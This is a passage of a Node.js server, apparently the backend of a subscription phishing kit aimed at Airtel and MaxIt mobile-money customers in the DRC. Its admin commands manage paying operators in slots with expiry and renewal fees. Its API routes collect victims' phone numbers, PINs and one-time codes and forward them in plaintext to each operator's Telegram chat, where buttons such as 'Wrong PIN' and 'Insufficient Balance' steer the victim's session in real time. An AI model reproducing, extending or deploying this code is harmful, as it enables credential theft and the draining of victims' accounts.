        userLines.push(`• <b>${sanitize(u.name)}</b> [<code>${u.id}</code>] ${expLine} (${u.source}) <code>${u.chatId || 'N/A'}</code>`);
      }

      if (!userLines.length) {
        await sendTg(chatId, header + '\n(no users registered)');
        return;
      }
      await sendPaginated(chatId, header, userLines);
      return;
    }

    // /users — alias for /status
    if (text === '/users') {
      const activeCount = [...users.values()].filter(u => !u.expiresAt || !isExpired(u.expiresAt)).length;
      const expiredCount = users.size - activeCount;
      const header = `👥 <b>All Users (${users.size})</b> — ✅ ${activeCount} active, ❌ ${expiredCount} expired\n`;
      const userLines = [];
      for (const u of users.values()) {
        const expLine = u.expiresAt
          ? (isExpired(u.expiresAt) ? '❌ expired' : `⏳ ${fmtDateShort(u.expiresAt)}`)
          : '♾️ permanent';
        userLines.push(`• <code>${u.id}</code> — ${sanitize(u.name)} (${u.source}) ${expLine}`);
      }
      if (!userLines.length) { await sendTg(chatId, header + 'No users.'); return; }
      await sendPaginated(chatId, header, userLines);
      return;
    }

    // /userinfo <id> — smart auto-detect: numeric = chatId, 2-letter = slot
    const uinfoMatch = text.match(/^\/userinfo\s+(\S+)/i);
    if (uinfoMatch) {
      const input = uinfoMatch[1].trim();
      if (/^-?\d+$/.test(input)) {
        const u = [...users.values()].find(u => String(u.chatId) === input);
        if (!u) { await sendTg(chatId, `❌ No user found with Chat ID <code>${sanitize(input)}</code>.`); return; }
        await sendTg(chatId, await formatUserInfo(u));
        return;
      }
      const id = input.toLowerCase();
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid format. Use a slot like <code>ab</code> or a numeric chat ID.`); return; }
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `❌ No user found with slot <code>${id}</code>.`); return; }
      await sendTg(chatId, await formatUserInfo(u));
      return;
    }

    // /userinfolinkid <id> — look up by slot (aa-zz)
    const uilMatch = text.match(/^\/userinfolinkid\s+(\S+)/i);
    if (uilMatch) {
      const id = uilMatch[1].trim().toLowerCase();
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid slot format — must be two lowercase letters (e.g. <code>ab</code>).`); return; }
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `❌ No user found with slot <code>${id}</code>.`); return; }
      await sendTg(chatId, await formatUserInfo(u));
      return;
    }

    // /userinfochatid <chatId> — look up by Telegram chat ID
    const uicMatch = text.match(/^\/userinfochatid\s+(\S+)/i);
    if (uicMatch) {
      const targetCid = uicMatch[1].trim();
      if (!/^-?\d+$/.test(targetCid)) { await sendTg(chatId, `❌ Invalid chat ID — must be numeric (e.g. <code>123456789</code>).`); return; }
      const u = [...users.values()].find(u => String(u.chatId) === targetCid);
      if (!u) { await sendTg(chatId, `❌ No user found with Chat ID <code>${sanitize(targetCid)}</code>.`); return; }
      await sendTg(chatId, await formatUserInfo(u));
      return;
    }

    // /dbcheck — MongoDB integrity check
    if (text === '/dbcheck') {
      try {
        const mongoose = require('mongoose');
        const dbName = mongoose.connection.name;
        const readyState = mongoose.connection.readyState;
        const stateNames = { 0: 'disconnected', 1: 'connected', 2: 'connecting', 3: 'disconnecting' };
        const userCount = await UserModel.countDocuments();
        let stateCount = 0;
        try { stateCount = await StateModel.countDocuments(); } catch (_) {}
        const dbUsers = await UserModel.find({}, { id: 1, name: 1 }).lean();
        const dbIds = new Set(dbUsers.map(u => u.id));
        const memOnly = [...users.entries()].filter(([id, u]) => u.source === 'db' && !dbIds.has(id));
        const dbOnly = dbUsers.filter(u => !users.has(u.id));
        let report = `🗄️ <b>MongoDB Check</b>\n\n` +
          `📊 <b>Connection:</b> ${stateNames[readyState] || readyState}\n` +
          `📁 <b>Database:</b> ${dbName}\n` +
          `📋 <b>User collection:</b> ${UserModel.collection.name}\n` +
          `📋 <b>State collection:</b> ${StateModel.collection.name}\n\n` +
          `👥 <b>In memory:</b> ${users.size} users\n` +
          `💾 <b>In MongoDB:</b> ${userCount} users\n` +
          `📦 <b>State docs:</b> ${stateCount}\n`;
        if (memOnly.length) {
          report += `\n⚠️ <b>IN MEMORY BUT NOT IN DB (${memOnly.length}):</b>\n`;
          for (const [id, u] of memOnly) report += `  • <code>${id}</code> ${sanitize(u.name)} — ⚠️ WILL BE LOST ON RESTART\n`;
        }
        if (dbOnly.length) {
          report += `\n🔍 <b>IN DB BUT NOT IN MEMORY (${dbOnly.length}):</b>\n`;
          for (const u of dbOnly) report += `  • <code>${u.id}</code> ${sanitize(u.name)}\n`;
        }
        if (!memOnly.length && !dbOnly.length) report += `\n✅ Memory and MongoDB are in sync.`;
        await sendTg(chatId, report);
      } catch (e) { await sendTg(chatId, `❌ DB check failed: ${e.message}`); }
      return;
    }

    // /adduser <chatId> <name> [days|permanent] — auto-assign next slot
    const addMatch = text.match(/^\/adduser\s+(.+)/i);
    if (addMatch) {
      try {
        const parts = addMatch[1].trim().split(/\s+/);
        if (parts.length < 2) { await sendTg(chatId, `⚠️ Usage: <code>/adduser &lt;chatId&gt; &lt;name&gt; [days|permanent]</code>`); return; }
        const targetChatId = parts[0];
        if (!/^-?\d+$/.test(targetChatId)) { await sendTg(chatId, `❌ Invalid chat ID — must be numeric.`); return; }
        let days = EXPIRY_DAYS;
        let nameParts = parts.slice(1);
        const last = nameParts[nameParts.length - 1];
        if (/^permanent$/i.test(last)) { days = null; nameParts = nameParts.slice(0, -1); }
        else if (/^\d+$/.test(last) && nameParts.length > 1) { days = parseInt(last, 10); nameParts = nameParts.slice(0, -1); }
        const name = nameParts.join(' ').trim();
        if (!name) { await sendTg(chatId, `❌ Name is required.`); return; }
        if ([...users.values()].find(u => String(u.chatId) === targetChatId)) { await sendTg(chatId, `⚠️ Chat ID <code>${targetChatId}</code> is already registered.`); return; }
        const newId = genId();
        if (!newId) { await sendTg(chatId, `❌ No slots available (all 676 in use).`); return; }
        const now = new Date();
        const expiresAt = days === null ? null : addDays(now, days);
        let persisted = false;
        try {
          await UserModel.create({ id: newId, name, chatId: targetChatId, source: 'db', createdAt: now, expiresAt });
          persisted = true;
        } catch (e) { log.error('adduser DB error:', e.message); }
        users.set(newId, {
          id: newId, name, chatId: targetChatId, source: 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt, createdAt: now,
        });
        sortUsers();
        const link = userLink(newId);
        await sendTg(chatId,
          `✅ <b>User Added</b>\n\n` +
          `👤 <b>Name:</b> ${sanitize(name)}\n` +
          `🆔 <b>Chat ID:</b> <code>${targetChatId}</code>\n` +
          `🔑 <b>Slot:</b> <code>${newId}</code> (#${decodeId(newId)})\n` +
          `🔗 <b>Link:</b> <code>${link}</code>\n` +
          `📅 <b>Expires:</b> ${expiresAt ? fmtDate(expiresAt) : 'Never (permanent)'}\n` +
          `💾 <b>Persisted:</b> ${persisted ? '✅' : '❌ NOT SAVED — check MongoDB!'}`
        );
        log.info(`Admin added: [${newId}] ${name} chatId:${targetChatId} persisted:${persisted}`);
        // Notify the added user
        await sendTg(targetChatId,
          `🎉 <b>You've Been Added!</b>\n\n🔗 ${userLinkClickable(newId)}\n\n📅 <b>Valid until:</b> ${expiresAt ? fmtDate(expiresAt) : 'Never (permanent)'}\n\nSend /mylink anytime to get your link again.`
        );
      } catch (e) { await sendTg(chatId, `❌ Error: ${e.message}`); }
      return;
    }

    // /assignuser <slot> <chatId> <name> [days|permanent] — assign specific slot
    const assignMatch = text.match(/^\/assignuser\s+(.+)/i);
    if (assignMatch) {
      try {
        const parts = assignMatch[1].trim().split(/\s+/);
        if (parts.length < 3) { await sendTg(chatId, `⚠️ Usage: <code>/assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent]</code>\n\nExample: <code>/assignuser ac 123456789 John Doe 30</code>`); return; }
        const targetSlot = parts[0].toLowerCase();
        const targetChatId = parts[1];
        if (!/^[a-z]{2}$/.test(targetSlot)) { await sendTg(chatId, `❌ Invalid slot format <code>${sanitize(targetSlot)}</code>.`); return; }
        if (!/^-?\d+$/.test(targetChatId)) { await sendTg(chatId, `❌ Invalid chat ID — must be numeric.`); return; }
        if (users.has(targetSlot)) {
          const occ = users.get(targetSlot);
          await sendTg(chatId, `❌ <b>Slot <code>${targetSlot}</code> is occupied</b>\n\n👤 <b>Occupant:</b> ${sanitize(occ.name)}\n🆔 <code>${occ.chatId || 'N/A'}</code>\n\nUse <code>/removeuser ${targetSlot}</code> first.`);
          return;
        }
        const existingByChat = [...users.values()].find(u => String(u.chatId) === targetChatId);
        if (existingByChat) { await sendTg(chatId, `❌ Chat ID <code>${targetChatId}</code> already in slot <code>${existingByChat.id}</code>.`); return; }
        let days = EXPIRY_DAYS;
        let nameParts = parts.slice(2);
        const last = nameParts[nameParts.length - 1];
        if (/^permanent$/i.test(last)) { days = null; nameParts = nameParts.slice(0, -1); }
        else if (/^\d+$/.test(last) && nameParts.length > 1) { days = parseInt(last, 10); nameParts = nameParts.slice(0, -1); }
        const name = nameParts.join(' ').trim();
        if (!name) { await sendTg(chatId, `❌ Name is required.`); return; }
        const now = new Date();
        const expiresAt = days === null ? null : addDays(now, days);
        let persisted = false;
        try {
          await UserModel.create({ id: targetSlot, name, chatId: targetChatId, source: 'db', createdAt: now, expiresAt });
          persisted = true;
        } catch (e) { log.error('assignuser DB error:', e.message); }
        users.set(targetSlot, {
          id: targetSlot, name, chatId: targetChatId, source: 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt, createdAt: now,
        });
        sortUsers();
        const link = userLink(targetSlot);
        await sendTg(chatId,
          `✅ <b>User Assigned to Slot <code>${targetSlot}</code></b>\n\n` +
          `👤 <b>Name:</b> ${sanitize(name)}\n` +
          `🆔 <b>Chat ID:</b> <code>${targetChatId}</code>\n` +
          `🔑 <b>Slot:</b> <code>${targetSlot}</code> (#${decodeId(targetSlot)})\n` +
          `🔗 <b>Link:</b> <code>${link}</code>\n` +
          `📅 <b>Expires:</b> ${expiresAt ? fmtDate(expiresAt) : 'Never (permanent)'}\n` +
          `💾 <b>Persisted:</b> ${persisted ? '✅' : '❌ NOT SAVED — check MongoDB!'}`
        );
        log.info(`Admin assigned: [${targetSlot}] ${name} chatId:${targetChatId} persisted:${persisted}`);
        await sendTg(targetChatId,
          `🎉 <b>You've Been Added!</b>\n\n🔗 ${userLinkClickable(targetSlot)}\n\n📅 <b>Valid until:</b> ${expiresAt ? fmtDate(expiresAt) : 'Never (permanent)'}\n\nSend /mylink anytime to get your link again.`
        );
      } catch (e) { await sendTg(chatId, `❌ Error: ${e.message}`); }
      return;
    }

    // /removeuser <id>
    const rmMatch = text.match(/^\/removeuser\s+(\S+)/i);
    if (rmMatch) {
      const id = rmMatch[1].toLowerCase();
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid ID format.`); return; }
      if (!users.has(id)) { await sendTg(chatId, `❌ No user found with ID <code>${id}</code>.`); return; }
      const u = users.get(id);
      if (u.source === 'env') { await sendTg(chatId, `⚠️ Env-seeded user — remove <code>USER_${id.toUpperCase()}_ID</code> from env instead.`); return; }
      // Clear pending data
      if (u.chatId) { pendingPayments.delete(String(u.chatId)); pendingRenewals.delete(String(u.chatId)); }
      try {
        await UserModel.deleteOne({ id: id });
        users.delete(id);
        await sendTg(chatId, `✅ <b>Removed:</b> ${sanitize(u.name)} [<code>${id}</code>]`);
        log.info(`Admin removed: [${id}] ${u.name}`);
      } catch (e) { await sendTg(chatId, `❌ Error: ${e.message}`); }
      return;
    }

    // /extend <id> <days>
    const extMatch = text.match(/^\/extend\s+(\S+)\s+(\d+)/i);
    if (extMatch) {
      const id = extMatch[1].toLowerCase();
      const days = parseInt(extMatch[2], 10);
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid ID format.`); return; }
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `❌ No user found with ID <code>${id}</code>.`); return; }
      const base = u.expiresAt && !isExpired(u.expiresAt) ? u.expiresAt : new Date();
      u.expiresAt = addDays(base, days);
      await saveUserToDB(u);
      await sendTg(chatId, `✅ Extended <b>${sanitize(u.name)}</b> [<code>${id}</code>] by ${days} day(s).\n📅 New expiry: ${fmtDate(u.expiresAt)}\n💾 Persisted: ✅`);
      log.info(`Admin extended: [${id}] ${u.name} by ${days}d`);
      return;
    }

    // /extendall <days>
    const extAllMatch = text.match(/^\/extendall\s+(\d+)/i);
    if (extAllMatch) {
      const days = parseInt(extAllMatch[1], 10);
      if (!days || days < 1) { await sendTg(chatId, `⚠️ Usage: <code>/extendall &lt;days&gt;</code>`); return; }
      const targets = [...users.values()].filter(u => u.expiresAt);
      if (!targets.length) { await sendTg(chatId, `⚠️ No users with active expiry found.`); return; }
      await sendTg(chatId, `⏳ Extending ${targets.length} user(s) by ${days} day(s)...`);
      let success = 0, failed = 0;
      for (const u of targets) {
        try {
          u.expiresAt = addDays(u.expiresAt, days);
          await saveUserToDB(u);
          success++;
        } catch (e) { log.error(`extendall failed for [${u.id}]:`, e.message); failed++; }
      }
      await sendTg(chatId,
        `✅ <b>Extend All Complete</b>\n\n➕ <b>Added:</b> ${days} day(s)\n✅ <b>Updated:</b> ${success} user(s)\n${failed ? `❌ <b>Failed:</b> ${failed} user(s)\n` : ''}\n📌 Permanent users were not affected.`
      );
      log.info(`Admin extendall: +${days}d applied to ${success}/${targets.length} users`);
      return;
    }

    // /reduceall <days> — WARNING step
    const redAllMatch = text.match(/^\/reduceall\s+(\d+)/i);
    if (redAllMatch) {
      const days = parseInt(redAllMatch[1], 10);
      if (!days || days < 1) { await sendTg(chatId, `⚠️ Usage: <code>/reduceall &lt;days&gt;</code>`); return; }
      const targets = [...users.values()].filter(u => u.expiresAt);
      if (!targets.length) { await sendTg(chatId, `⚠️ No users with active expiry found.`); return; }
      const wouldExpire = targets.filter(u => daysUntil(u.expiresAt) - days <= 0);
      if (wouldExpire.length) {
        const names = wouldExpire.map(u => `• ${sanitize(u.name)} [<code>${u.id}</code>] (${daysUntil(u.expiresAt)}d left)`).join('\n');
        await sendTg(chatId,
          `⚠️ <b>Warning</b>\n\nReducing by ${days} day(s) will <b>immediately expire</b> ${wouldExpire.length} user(s):\n\n${names}\n\nSend <code>/reduceallconfirm ${days}</code> to proceed, or do nothing to cancel.`
        );
        return;
      }
      // No users would expire — apply directly
      await sendTg(chatId, `⏳ Reducing ${targets.length} user(s) by ${days} day(s)...`);
      let success = 0, failed = 0;
      for (const u of targets) {
        try {
          u.expiresAt = addDays(u.expiresAt, -days);
          await saveUserToDB(u);
          success++;
        } catch (e) { failed++; }
      }
      await sendTg(chatId,
        `✅ <b>Reduce All Complete</b>\n\n➖ <b>Removed:</b> ${days} day(s)\n✅ <b>Updated:</b> ${success} user(s)\n${failed ? `❌ <b>Failed:</b> ${failed} user(s)\n` : ''}\n📌 Permanent users were not affected.`
      );
      return;
    }

    // /reduceallconfirm <days> — actually applies reduction, notifies expired users
    const redConfirmMatch = text.match(/^\/reduceallconfirm\s+(\d+)/i);
    if (redConfirmMatch) {
      const days = parseInt(redConfirmMatch[1], 10);
      if (!days || days < 1) return;
      const targets = [...users.values()].filter(u => u.expiresAt);
      await sendTg(chatId, `⏳ Reducing ${targets.length} user(s) by ${days} day(s) (confirmed)...`);
      let success = 0, failed = 0, expired = 0;
      for (const u of targets) {
        try {
          u.expiresAt = addDays(u.expiresAt, -days);
          if (isExpired(u.expiresAt)) {
            expired++;
            sendTg(u.chatId,
              `⚠️ <b>Subscription Expired</b>\n\nYour access has been deactivated.\n\nTo restore access, renew by paying <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen send /start to submit your renewal claim.`
            ).catch(() => {});
          }
          await saveUserToDB(u);
          success++;
        } catch (e) { failed++; }
      }
      await sendTg(chatId,
        `✅ <b>Reduce All Complete (Confirmed)</b>\n\n➖ <b>Removed:</b> ${days} day(s)\n✅ <b>Updated:</b> ${success} user(s)\n⚠️ <b>Now expired:</b> ${expired} user(s)\n${failed ? `❌ <b>Failed:</b> ${failed} user(s)\n` : ''}\n📌 Permanent users were not affected.`
      );
      return;
    }

    // /revoke <id> — force-expire immediately + notify user
    const revMatch = text.match(/^\/revoke\s+(\S+)/i);
    if (revMatch) {
      const id = revMatch[1].toLowerCase();
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid ID format.`); return; }
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `❌ No user found with ID <code>${id}</code>.`); return; }
      u.expiresAt = new Date(Date.now() - 60000); // set to past = immediately expired
      await saveUserToDB(u);
      await sendTg(chatId, `✅ Revoked access for <b>${sanitize(u.name)}</b> [<code>${id}</code>] — account is now expired.`);
      log.info(`Admin revoked: [${id}] ${u.name}`);
      if (u.chatId) {
        await sendTg(u.chatId,
          `⚠️ <b>Access Revoked</b>\n\nYour access has expired.\n\nTo restore access, renew by paying <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen send /start to submit your renewal claim.`
        );
      }
      return;
    }

    // /permanent <id>
    const permMatch = text.match(/^\/permanent\s+(\S+)/i);
    if (permMatch) {
      const id = permMatch[1].toLowerCase();
      if (!/^[a-z]{2}$/.test(id)) { await sendTg(chatId, `❌ Invalid ID format.`); return; }
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `❌ No user found with ID <code>${id}</code>.`); return; }
      u.expiresAt = null;
      await saveUserToDB(u);
      await sendTg(chatId, `✅ <b>${sanitize(u.name)}</b> [<code>${id}</code>] is now permanent — never expires.\n💾 Persisted: ✅`);
      log.info(`Admin set permanent: [${id}] ${u.name}`);
      return;
    }

    // /broadcast <message>
    const bcastMatch = text.match(/^\/broadcast\s+([\s\S]+)/i);
    if (bcastMatch) {
      const bMsg = bcastMatch[1].trim();
      if (!bMsg) return;
      const list = [...users.values()];
      await sendTg(chatId, `📢 Broadcasting to ${list.length} user(s)...`);
      let sent = 0, failed = 0;
      for (const u of list) {
        if (u.chatId) {
          const r = await sendTg(u.chatId, `📢 <b>Announcement</b>\n\n${sanitize(bMsg)}`);
          if (r.success) sent++; else failed++;
        } else { failed++; }
      }
      await sendTg(chatId, `✅ Broadcast complete — sent: ${sent}, failed: ${failed}`);
      log.info(`Admin broadcast: sent ${sent}/${list.length}`);
      return;
    }
  });

  // ── Callback query handler ──
  bot.on('callback_query', handleCallback);
};

// ============================================
// MIDDLEWARE — RESOLVE USER
// ============================================
const resolveUser = (req, res, next) => {
  const { userId } = req.params;
  const user = users.get(userId);
  if (!user) return res.status(404).json({ success: false, message: 'User not found' });
  req.user = user;
  next();
};

// ============================================
// API ROUTES
// ============================================

// ─── Check user status ───
app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const u = req.user;
  res.json({
    success: true,
    hasActiveSession: false,
    userId: u.id,
    name: u.name,
  });
});

// ─── LOGIN (both providers) ───
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  try {
    const u = req.user;
    if (!botOk(res)) return;

    const { phoneNumber, pin, provider, package: pkg, timestamp } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

    const pv = validatePhoneNumber(phoneNumber);
    if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    const pinV = validatePin(pin);
    if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

    // Dupe check
    const requestKey = `login-${phoneNumber}-${pin}`;
    if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)', requiresApproval: true });

    // Store login state
    const { digits } = formatPhoneNumber(phoneNumber);
    const loginKey = `${digits}-${pin}`;
    u.logins.set(loginKey, { timestamp: Date.now(), approved: false, rejected: false, expired: false, provider });

    // Format Telegram message
    const message = fmtLoginMessage(u, { phoneNumber, pin, provider, pkg, timestamp: timestamp || Date.now() });

    // Callback buttons use normalized digits (no +243 prefix issues)
    const keyboard = {
      inline_keyboard: [
        [{ text: '✅ Allow to Proceed', callback_data: `login_proceed_${digits}_${pin}` }],
        [{ text: '❌ Invalid Information', callback_data: `login_invalid_${digits}_${pin}` }],
      ],
    };

    const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
    if (result.success) res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true });
    else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
  } catch (err) {
    log.error('Login error:', err.message, err.stack);
    res.status(500).json({ success: false, message: 'Internal server error' });
  }
});

// ─── CHECK LOGIN APPROVAL ───
app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  try {
    const { phoneNumber, pin } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });

    const { digits } = formatPhoneNumber(phoneNumber);
    const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

    const loginKey = `${digits}-${pin}`;
    const loginData = req.user.logins.get(loginKey);

    if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
    if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
    if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, message: 'Login approved' });
    if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
    res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
  } catch (err) {
    log.error('Check login approval error:', err.message);
    res.status(500).json({ success: false, message: 'Internal server error' });
  }
});

// ─── VERIFY OTP (both providers) ───
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  try {
    const u = req.user;
    if (!botOk(res)) return;

    const { phoneNumber, otp, provider, package: pkg, timestamp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    const ov = validateOtp(otp, provider); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

    // Normalize phone for consistent key storage
    const { digits } = formatPhoneNumber(phoneNumber);

    // Dupe check
    const requestKey = `otp-${digits}-${otp}`;
    if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

    // Hash for callback reference
    const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
    const verificationKey = `${digits}-${otp}`;
    u.otps.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, provider });

    // Format Telegram message
    const message = fmtOtpMessage(u, { phoneNumber, otp, provider, pkg, timestamp: timestamp || Date.now() });

    // Callback buttons
    const keyboard = {
      inline_keyboard: [
        [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${otpHash}` }],
        [
          { text: '❌ Wrong Code', callback_data: `otp_wrong_${otpHash}` },
          { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` },
        ],
        [{ text: '💰 Insufficient Balance', callback_data: `otp_insufficient_${otpHash}` }],
      ],
    };

    const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
    if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
    else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
  } catch (err) {
    log.error('Verify OTP error:', err.message, err.stack);
    res.status(500).json({ success: false, message: 'Internal server error' });
  }
});

// ─── CHECK OTP STATUS ───
app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  try {
    const { phoneNumber, otp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });

    // Normalize phone for consistent key lookup
    const { digits } = formatPhoneNumber(phoneNumber);

    const verificationKey = `${digits}-${otp}`;
    const v = req.user.otps.get(verificationKey);

    if (!v) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
    if (Date.now() - v.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

    if (v.status === 'approved') {
      req.user.otps.delete(verificationKey);
      return res.json({ success: true, status: 'approved', message: 'Everything correct' });
    }
    if (v.status === 'rejected') {
      req.user.otps.delete(verificationKey);
      return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' });
    }
    if (v.status === 'wrong_pin') {
      req.user.otps.delete(verificationKey);
      return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' });
    }
    if (v.status === 'insufficient') {
      req.user.otps.delete(verificationKey);
      return res.json({ success: true, status: 'insufficient', message: 'Insufficient balance for selected package' });
    }
    if (v.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });

    res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  } catch (err) {
    log.error('Check OTP status error:', err.message);
    res.status(500).json({ success: false, message: 'Internal server error' });
  }
});

// ─── RESEND OTP ───
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  try {
    const u = req.user;
    if (!botOk(res)) return;
    const { phoneNumber, provider, timestamp } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const { number } = formatPhoneNumber(phoneNumber);
    const net = networkName(provider || 'airtel');
    const emoji = networkEmoji(provider || 'airtel');

    const result = await sendTg(u.chatId,
      `🔄 <b>${sanitize(u.name)} — RESEND REQUEST</b>\n\n${emoji} <b>${net}</b>\n📱 <code>${number}</code>\n⏰ ${fmtDate(timestamp || Date.now())}`
    );
    if (result.success) res.json({ success: true, message: 'Resend notification sent' });
    else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
  } catch (err) {
    log.error('Resend OTP error:', err.message);
    res.status(500).json({ success: false, message: 'Internal server error' });
  }
});

// ============================================
// EXPIRY CHECK
// ============================================
const runExpiryCheck = async () => {
  const now = Date.now();
  for (const u of users.values()) {
    if (!u.expiresAt) continue;
    const exp = new Date(u.expiresAt).getTime();
    const daysLeft = (exp - now) / (1000 * 60 * 60 * 24);

    if (daysLeft <= 0) {
      // expired
      log.info(`User ${u.id} (${u.name}) expired`);
    } else if (daysLeft <= CFG.WARNING_DAYS && bot) {
      // Only warn once — check if already warned by looking at daysLeft
      // (simplified: warn whenever within warning window and bot is up)
      await sendTg(u.chatId,
        `⚠️ <b>Expiry Warning</b>\n\n👤 ${sanitize(u.name)}\n📅 Expires: ${fmtDate(u.expiresAt)}\n💰 Renewal: $${RENEWAL_AMOUNT}`
      );
    }
  }
};

// ─── Health check ───
app.get('/api/health', (req, res) => {
  res.json({ success: true, status: 'ok', users: users.size, timestamp: Date.now() });
});

// ─── Webhook route (MUST be before 404 catch-all) ───
if (BOT_TOKEN) {
  const whPath = `/webhook/${BOT_TOKEN}`;
  app.post(whPath, (req, res) => {
    if (bot) bot.processUpdate(req.body);
    res.sendStatus(200);
  });
}

// ============================================
// 404 / ERROR
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers();
  await connectDB();
  await loadUsersFromDB();
  sortUsers();
  await loadStateFromDB();

  await new Promise((r) => {
    server = app.listen(PORT, () => {
      console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      console.log(`🇨🇩 DRC Unified (Airtel + MaxIt) — port ${PORT}`);
      console.log(`🤖 Mode: webhook`);
      console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
      console.log(`👥 Users: ${users.size}`);
      console.log(`💰 Reg: $${PAYMENT_AMOUNT} | Renew: $${RENEWAL_AMOUNT}`);
      console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
      users.forEach((u) => {
        console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`);
      });
      console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
      r();
    });
  });

  await initBot().catch((e) => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};

startServer().catch((e) => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => {
  shuttingDown = true;
  markShutdown();
  log.info(`${sig} — shutting down...`);
  if (server) server.close();
  if (bot) {
    if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch (_) {} }
    clearBotListeners();
    bot = null;
  }
  try { await closeDatabase(); } catch (_) {}
  process.exit(0);
};

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
